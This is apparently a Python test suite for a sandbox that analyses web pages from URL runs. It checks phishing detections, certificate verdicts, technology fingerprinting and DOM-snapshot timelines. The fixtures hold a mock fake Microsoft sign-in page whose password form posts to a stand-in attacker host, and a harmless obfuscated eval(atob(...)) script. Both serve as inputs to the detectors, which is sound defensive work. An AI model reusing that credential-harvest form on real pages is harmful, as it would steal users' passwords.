"""Tests for the web-page analysis of a URL run (#4338 addendum 2): pages from
the gateway's flows and the browser's DOM snapshots, the DOM diff, detections,
certificate verdicts, statistics, technologies from a Wappalyzer-format set,
and the launcher's DevTools snapshot code. Real files, no mocks."""

import json
import sys
import tempfile
import unittest
from argparse import Namespace
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import webpage  # noqa: E402
import webtech  # noqa: E402
import winsbx  # noqa: E402

SERVED = b'<html><head><title>Sign in</title><meta name="generator" content="WordPress 6.4"></head><body><div id=app></div></body></html>'
RENDERED = (
    '<html><head><title>Microsoft account</title></head><body><div id="app"><form action="https://collect.attacker.example/p">'
    "<input type=\"password\"></form></div><script>eval(atob('YWxlcnQoMSk='))</script></body></html>"
)
NAV = [["sec-fetch-dest", "document"], ["sec-fetch-mode", "navigate"], ["sec-fetch-site", "none"]]


def flow(i, t, url, status=200, ctype="text/html", body=None, headers=None, system=False):
    return {
        "i": i,
        "ts_start": t,
        "ts_end": t + 0.1,
        "method": "GET",
        "url": url,
        "scheme": url.split(":")[0],
        "host": url.split("/")[2],
        "http_version": "HTTP/2.0",
        "pseudo_headers": [[":method", "GET"]],
        "request_headers": []
        if system
        else (headers or [["sec-fetch-dest", "script"], ["sec-fetch-site", "same-origin"]]),
        "status": status,
        "reason": "",
        "response_headers": [["server", "nginx/1.25.3"], ["content-type", ctype]],
        "content_type": ctype,
        "server_ip": "1.2.3.4",
        "server_port": 443,
        "sni": url.split("/")[2],
        "tls_version": "TLSv1.3",
        "alpn": "h2",
        "chain": "login.evil.example|aa" if i == 1 else "",
        "request_body": {"offset": None, "len": 0, "size": 0},
        "response_body": body or {"offset": None, "len": 0, "size": 0},
        "response_raw_size": 10,
        "error": "",
    }


def fixture(tmp: Path) -> Namespace:
    ext = tmp / "extract"
    ext.mkdir()
    (ext / "bodies.bin").write_bytes(SERVED)
    flows = [
        flow(0, 99.0, "https://www.bing.com/WS/Init", headers=NAV),
        flow(
            1,
            100.0,
            "https://login.evil.example/",
            body={"offset": 0, "len": len(SERVED), "size": len(SERVED)},
            headers=NAV,
        ),
        flow(2, 100.5, "https://login.evil.example/app.js", ctype="application/javascript"),
        flow(3, 101.0, "https://edge.microsoft.com/update", system=True),
        # The browser's new-tab page, fetched after the target: not one of its pages.
        flow(4, 102.0, "https://www.bing.com/WS/Init", headers=NAV),
        # A script's fetch of a binary is not a download.
        flow(5, 103.0, "https://login.evil.example/blob", ctype="application/octet-stream"),
    ]
    (ext / "mitm-extract.json").write_text(
        json.dumps(
            {
                "flows": flows,
                "body_bytes": len(SERVED),
                "certs": {
                    "aa": {
                        "sha256": "aa",
                        "cn": "login.evil.example",
                        "issuer": "CN=R11",
                        "sans": ["login.evil.example"],
                    }
                },
                "chains": {
                    "login.evil.example|aa": {
                        "server_name": "login.evil.example",
                        "chain": ["aa"],
                        "valid": False,
                        "error": "expired",
                    }
                },
            }
        )
    )
    dom = tmp / "browser" / "dom"
    dom.mkdir(parents=True)
    snap = {
        "url": "https://login.evil.example/",
        "title": "Microsoft account",
        "html": RENDERED,
        "counts": {"scripts": 1, "images": 0, "links": 0, "forms": 1, "iframes": 0},
        "forms": [{"action": "https://collect.attacker.example/p", "password": True}],
        "scripts": ["https://login.evil.example/app.js"],
    }
    (dom / "001-abcd.json").write_text(
        json.dumps(
            {
                "apiary": {"seq": 1, "t": 105.0, "target": "abcd"},
                "id": 3,
                "result": {"result": {"type": "string", "value": json.dumps(snap)}},
            }
        )
    )
    (dom / "002-bad.json").write_text("{not json")
    feed = tmp / "feed.jsonl"
    feed.write_text(
        json.dumps(
            {
                "k": "dns",
                "response": True,
                "qname": "login.evil.example",
                "answers": [{"type": "A", "value": "1.2.3.4"}],
                "t": 99.9,
            }
        )
        + "\n"
    )
    tech = tmp / "webtech" / "technologies"
    tech.mkdir(parents=True)
    (tech / "n.json").write_text(
        json.dumps(
            {
                "Nginx": {
                    "cats": [22],
                    "headers": {"Server": "nginx(?:/([\\d.]+))?\\;version:\\1"},
                },
                "Broken": {"html": "(unclosed"},
            }
        )
    )
    (tech / "w.json").write_text(
        json.dumps(
            {
                "WordPress": {
                    "cats": [1],
                    "meta": {"generator": "^WordPress ?([\\d.]+)?\\;version:\\1"},
                    "implies": "PHP",
                },
                "PHP": {"cats": [27]},
            }
        )
    )
    (tmp / "webtech" / "categories.json").write_text(
        json.dumps({"22": {"name": "Web servers"}, "1": {"name": "CMS"}})
    )
    frames = tmp / "frames.json"
    frames.write_text(json.dumps({"frames": [{"index": 0, "at": "2026-12-05T05:00:00Z"}]}))
    return Namespace(
        target="https://login.evil.example/",
        job="windows-x",
        extract=ext,
        browser_dir=tmp / "browser",
        browser_json=None,
        feed=feed,
        frames=frames,
        webtech=tmp / "webtech",
        geo=None,
    )


class WebPage(unittest.TestCase):
    def test_pages_start_at_the_target_and_carry_their_evidence(self):
        with tempfile.TemporaryDirectory() as tmp:
            data = webpage.build(fixture(Path(tmp)))
            self.assertEqual([p["url"] for p in data["pages"]], ["https://login.evil.example/"])
            page = data["pages"][0]
            self.assertEqual(page["title"], "Microsoft account")
            names = {d["name"] for d in page["detections"]}
            self.assertIn("Possible fake Microsoft sign-in page", names)
            self.assertIn("Credentials form posts to another domain", names)
            self.assertIn("Obfuscated script", names)
            self.assertIn("Invalid TLS certificate", names)
            self.assertEqual(page["verdict"], "malicious")
            self.assertEqual(page["tls"]["chain"][0]["cn"], "login.evil.example")
            self.assertEqual(page["url_parts"]["domain"], "evil.example")
            self.assertEqual(page["dns"][0], {"type": "A", "value": "1.2.3.4", "country": ""})
            self.assertGreater(page["dom"]["changes"], 0)
            self.assertIn('+<input type="password">', page["dom"]["diffs"][0]["diff"])
            self.assertEqual(
                page["stats"]["requests"], 3
            )  # the browser's own update check and new-tab page are not the page's
            self.assertNotIn("The page started a download", names)
            techs = {t["name"]: t for t in page["technologies"]}
            self.assertEqual(techs["Nginx"]["version"], "1.25.3")
            self.assertEqual(techs["WordPress"]["version"], "6.4")
            self.assertIn("PHP", techs)
            self.assertEqual(techs["Nginx"]["categories"], ["Web servers"])
            self.assertTrue(next(r for r in data["requests"] if r["i"] == 3)["system"])
            self.assertEqual(page["screenshots"][0]["index"], 0)

    def test_start_pages_are_dropped_when_the_target_was_not_intercepted(self):
        with tempfile.TemporaryDirectory() as tmp:
            ns = fixture(Path(tmp))
            ns.target = "https://elsewhere.example/"  # reached over HTTP/3: not in the flows
            data = webpage.build(ns)
            self.assertEqual([p["url"] for p in data["pages"]], ["https://login.evil.example/"])

    def test_main_writes_bounded_json(self):
        with tempfile.TemporaryDirectory() as tmp:
            ns = fixture(Path(tmp))
            out = Path(tmp) / "w.json"
            argv = [
                "--out",
                str(out),
                "--job",
                "windows-x",
                "--target",
                ns.target,
                "--extract",
                str(ns.extract),
                "--browser-dir",
                str(ns.browser_dir),
                "--feed",
                str(ns.feed),
            ]
            self.assertEqual(webpage.main(argv), 0)
            self.assertEqual(json.loads(out.read_text())["pages"][0]["id"], "1")
            with self.assertRaises(SystemExit):
                webpage.main(["--out", str(out), "--job", "../x", "--target", ns.target])

    def test_no_interception_says_what_is_missing(self):
        with tempfile.TemporaryDirectory():
            ns = Namespace(
                target="https://example.com/",
                job="j",
                extract=None,
                browser_dir=None,
                browser_json=None,
                feed=None,
                frames=None,
                webtech=None,
                geo=None,
            )
            data = webpage.build(ns)
            self.assertEqual(data["pages"][0]["url"], "https://example.com/")
            self.assertEqual(len(data["notes"]), 2)

    def test_registrable_domain(self):
        self.assertEqual(webpage.registrable("a.b.example.co.uk"), "example.co.uk")
        self.assertEqual(webpage.registrable("www.shop.example.rocks"), "example.rocks")
        self.assertEqual(webpage.registrable("1.2.3.4"), "1.2.3.4")


class Fingerprints(unittest.TestCase):
    def test_patterns(self):
        regex, version, confidence = webtech.parse_pattern(
            "jquery-([\\d.]+)\\.js\\;version:\\1\\;confidence:50"
        )
        self.assertEqual((version, confidence), ("\\1", 50))
        self.assertIsNone(webtech.parse_pattern("(unclosed"))
        self.assertEqual(
            webtech.meta_tags('<meta name="Generator" content="Hugo 0.1">'),
            {"generator": "Hugo 0.1"},
        )
        self.assertEqual(webtech.script_sources('<script async src="/a.js"></script>'), ["/a.js"])


class SysmonReplay(unittest.TestCase):
    def test_processes_and_files_become_timed_events(self):
        events = winsbx.sysmon_events(
            [
                {
                    "pid": 8136,
                    "ppid": 1560,
                    "image": "C:\\Windows\\System32\\powershell.exe",
                    "command_line": "powershell -File x.ps1",
                    "started_at": "2026-12-04T20:30:31.8810783Z",
                },
                {"pid": "bad"},
                {"pid": 1, "image": "x.exe", "started_at": "not a time"},
            ],
            [
                {
                    "path": "C:\\Users\\u\\Downloads\\a.ps1",
                    "process": "powershell.exe",
                    "at": "2026-12-04T20:30:04.1085203Z",
                    "op": "create",
                },
                {"op": "create"},
            ],
        )
        self.assertEqual([e["k"] for e in events], ["proc", "file"])
        self.assertEqual(events[0]["name"], "powershell.exe")
        self.assertAlmostEqual(events[0]["t"], 1796416231.881, places=2)
        self.assertEqual(events[1]["op"], "create")


class Launcher(unittest.TestCase):
    def test_chromium_runs_take_dom_snapshots_over_a_local_devtools_port(self):
        script = winsbx.url_launcher("https://example.com/", "edge", "open", 290)
        self.assertIn("--remote-debugging-port=$cdpPort", script)
        self.assertIn("Page.createIsolatedWorld", script)
        self.assertIn("http://127.0.0.1:$cdpPort/json/list", script)
        self.assertEqual(script.count("DomSnapshot $snapSeq"), 2)
        firefox = winsbx.url_launcher("https://example.com/", "firefox", "open", 290)
        self.assertNotIn("DomSnapshot", firefox)


class SnapshotTimelineTests(unittest.TestCase):
    """dash#612 item 26: each DOM snapshot with its time, trigger and screenshot."""

    def snap(self, seq, t, trigger="timer", shot="", html="<html></html>"):
        return {
            "seq": seq,
            "t": t,
            "trigger": trigger,
            "shot": shot,
            "target": "abcd",
            "url": "https://a.example/",
            "title": "A",
            "html": html,
        }

    def test_the_launchers_screenshot_wins_then_the_nearest_frame_then_none(self):
        frames = [
            {"index": 0, "at": "1970-01-01T00:01:40Z"},
            {"index": 3, "at": "1970-01-01T00:02:10Z"},
        ]
        timeline = webpage.snapshot_timeline(
            [
                self.snap(1, 101.0, "navigation", "001-abcd.jpg"),
                self.snap(2, 128.0),
                self.snap(3, 400.0, "close"),
            ],
            "windows-x",
            frames,
        )
        self.assertEqual(timeline[0]["screenshot_file"], "windows-x.dom-001-abcd.jpg")
        self.assertEqual(timeline[0]["trigger"], "navigation")
        self.assertEqual(timeline[0]["at"], "1970-01-01T00:01:41Z")
        self.assertEqual(timeline[1]["screenshot_file"], "windows-x.shot-03.png")
        self.assertIsNone(timeline[2]["screenshot_file"])

    def test_a_frame_is_never_borrowed_across_a_navigation(self):
        frames = [
            {"index": 1, "at": "1970-01-01T00:01:45Z"},
            {"index": 2, "at": "1970-01-01T00:01:35Z"},
        ]
        timeline = webpage.snapshot_timeline(
            [self.snap(1, 100.0), self.snap(2, 104.0, "navigation"), self.snap(3, 110.0)],
            "j",
            frames,
        )
        # 1 (t=100) may not take frame 1 (t=105): page 2 had already loaded.
        self.assertEqual(
            [e["screenshot_file"] for e in timeline],
            ["j.shot-02.png", "j.shot-01.png", "j.shot-01.png"],
        )

    def test_the_html_is_bounded_and_says_so(self):
        big = "x" * (webpage.MAX_TIMELINE_HTML + 5)
        entry = webpage.snapshot_timeline([self.snap(1, 1.0, html=big)], "j", [])[0]
        self.assertEqual(len(entry["html"]), webpage.MAX_TIMELINE_HTML)
        self.assertTrue(entry["html_truncated"])
        self.assertEqual(entry["html_size"], len(big))

    def test_a_snapshot_file_carries_its_trigger_and_screenshot(self):
        with tempfile.TemporaryDirectory() as tmp:
            dom = Path(tmp) / "dom"
            dom.mkdir()
            value = json.dumps({"url": "https://a.example/", "title": "A", "html": "<p>"})
            answer = {"result": {"result": {"value": value}}}
            (dom / "001-abcd.json").write_text(
                json.dumps(
                    {
                        "apiary": {"seq": 1, "t": 5.0, "target": "abcd", "trigger": "navigation"},
                        **answer,
                    }
                )
            )
            (dom / "001-abcd.jpg").write_bytes(b"\xff\xd8\xff\xe0")
            (dom / "002-abcd.json").write_text(
                json.dumps(
                    {"apiary": {"seq": 2, "t": 9.0, "target": "abcd", "trigger": "bogus"}, **answer}
                )
            )
            snaps = webpage.dom_snapshots(Path(tmp))
            self.assertEqual(
                [(s["trigger"], s["shot"]) for s in snaps],
                [("navigation", "001-abcd.jpg"), ("timer", "")],
            )

    def test_only_the_launchers_jpegs_are_exported(self):
        with tempfile.TemporaryDirectory() as tmp:
            dom, results = Path(tmp) / "dom", Path(tmp) / "results"
            dom.mkdir()
            results.mkdir()
            (dom / "001-abcd.jpg").write_bytes(b"\xff\xd8\xff\xe0rest")
            (dom / "002-abcd.jpg").write_bytes(b"<html>not a jpeg")
            (dom / "evil name.jpg").write_bytes(b"\xff\xd8\xff")
            (dom / "003-abcd.jpg").symlink_to(dom / "001-abcd.jpg")
            self.assertEqual(winsbx.export_dom_shots(dom, results, "windows-x"), 1)
            self.assertEqual([p.name for p in results.iterdir()], ["windows-x.dom-001-abcd.jpg"])

    def test_the_launcher_snapshots_on_navigation_with_a_screenshot(self):
        script = winsbx.url_launcher("https://example.com/", "edge", "open", 290)
        self.assertIn("Page.captureScreenshot", script)
        self.assertIn("function NavWatch", script)
        self.assertIn("DomSnapshot $script:snapSeq 'navigation'", script)
        self.assertIn("DomSnapshot $snapSeq 'timer'", script)
        self.assertIn("DomSnapshot $snapSeq 'close'", script)
        self.assertIn('"trigger":"\' + $trigger', script)


if __name__ == "__main__":
    unittest.main()
